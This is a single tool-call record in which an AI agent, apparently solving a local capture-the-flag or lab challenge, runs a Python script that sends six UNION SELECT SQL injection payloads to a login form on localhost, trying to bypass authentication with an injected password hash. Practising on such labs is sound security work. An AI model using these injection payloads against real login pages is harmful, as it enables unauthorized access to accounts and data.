# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport hashlib, urllib.request, urllib.parse\npw='zzz'\nmd5=hashlib.md5(pw.encode()).hexdigest()\n# combos: place pw-hash in each of 3 columns, username in others\ncases={\n 'u=1,p=2': f\"xxx' UNION SELECT '1','{md5}','3'-- -\",\n 'u=1,p=3': f\"xxx' UNION SELECT '1','2','{md5}'-- -\",\n 'u=2,p=1': f\"xxx' UNION SELECT '{md5}','zzz','3'-- -\",\n 'u=3,p=1': f\"xxx' UNION SELECT '{md5}','2','zzz'-- -\",\n 'u=2,p=3': f\"xxx' UNION SELECT '1','zzz','{md5}'-- -\",\n 'u=3,p=2': f\"xxx' UNION SELECT '1','{md5}','zzz'-- -\",\n}\nfor n,u in cases.items():\n    data=urllib.parse.urlencode({'username':u,'password':pw,'submit':'submit'}).encode()\n    r=urllib.request.urlopen(urllib.request.Request('http://127.0.0.1:32827/index.php',data=data),timeout=10)\n    print(n, r.read().decode())\nEOF","timeout":60},"identifier":"union_combo_cols"}
```

